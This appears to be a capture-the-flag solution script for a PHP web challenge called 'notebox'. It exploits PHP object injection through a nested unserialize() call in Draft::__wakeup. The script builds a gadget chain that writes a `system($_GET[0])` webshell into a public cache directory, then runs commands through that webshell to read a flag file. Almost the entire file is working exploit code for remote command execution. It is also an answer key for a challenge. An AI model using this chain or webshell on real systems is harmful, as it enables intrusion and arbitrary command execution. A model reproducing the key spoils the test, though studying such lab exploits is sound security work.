#!/usr/bin/env python3
"""Solution for web-pop-vault ("notebox").

Modelled on CVE-2026-144942: a form-field value ends up in unserialize() and
becomes PHP object injection. Here the import path looks fixed - it calls
unserialize() with `allowed_classes => ['Note', 'Draft']` - but `Draft::__wakeup`
unserializes the snapshot it carries, this time with no allow-list at all.
That second, unrestricted call is the bug.

Gadget chain:
    Draft  (allowed)  -> __wakeup() -> unserialize(raw)
    Theme  (hidden)   -> __destruct() at shutdown -> Cache::put($name, $css)
    Cache::put        -> file_put_contents('/var/www/html/cache/'.basename($name), $data)

So a Theme whose name ends in .php and whose css is PHP writes a webshell into
the public cache directory; /var/lib/notebox/flag is only reachable from code.

Usage:  python3 solution/solve.py [--url http://127.0.0.1:8085]
"""
import argparse
import base64
import http.cookiejar
import re
import sys
import time
import urllib.parse
import urllib.request

FLAG_RE = re.compile(r"rectf26\{[^}]+\}")


def ser_str(value: str) -> str:
    return f's:{len(value)}:"{value}";'


def ser_obj(cls: str, props: list[tuple[str, str]]) -> str:
    body = "".join(f's:{len(k)}:"{k}";{v}' for k, v in props)
    return f'O:{len(cls)}:"{cls}":{len(props)}:{{{body}}}'


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="http://127.0.0.1:8085")
    args = ap.parse_args()
    base = args.url.rstrip("/")

    payload = '<?= system($_GET[0]); ?>'
    theme = ser_obj("Theme", [("name", ser_str("shell.php")), ("css", ser_str(payload))])
    outer = ser_obj("Draft", [("title", ser_str("smuggled")), ("raw", ser_str(theme))])
    bundle = base64.b64encode(outer.encode()).decode()
    print(f"[*] bundle: {len(outer)} bytes of serialised data, inner Draft.raw is unrestricted")

    jar = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    with opener.open(base + "/?r=import",
                     urllib.parse.urlencode({"bundle": bundle}).encode(), timeout=10) as r:
        body = r.read().decode()
    print("[*] import response:", body[:60].replace("\n", " "))

    # Theme::__destruct runs when the request's objects are released, i.e. right
    # about now, so the file is on disk before the next request.
    time.sleep(0.3)
    url = base + "/cache/shell.php?0=" + urllib.parse.quote("cat /var/lib/notebox/flag")
    try:
        with opener.open(url, timeout=10) as r:
            out = r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        print(f"[-] webshell returned {e.code}")
        return 1

    m = FLAG_RE.search(out)
    if not m:
        print("[-] no flag in the webshell output:", out[:200])
        return 1
    print(m.group(0))
    print(m.group(0))
    return 0


if __name__ == "__main__":
    sys.exit(main())
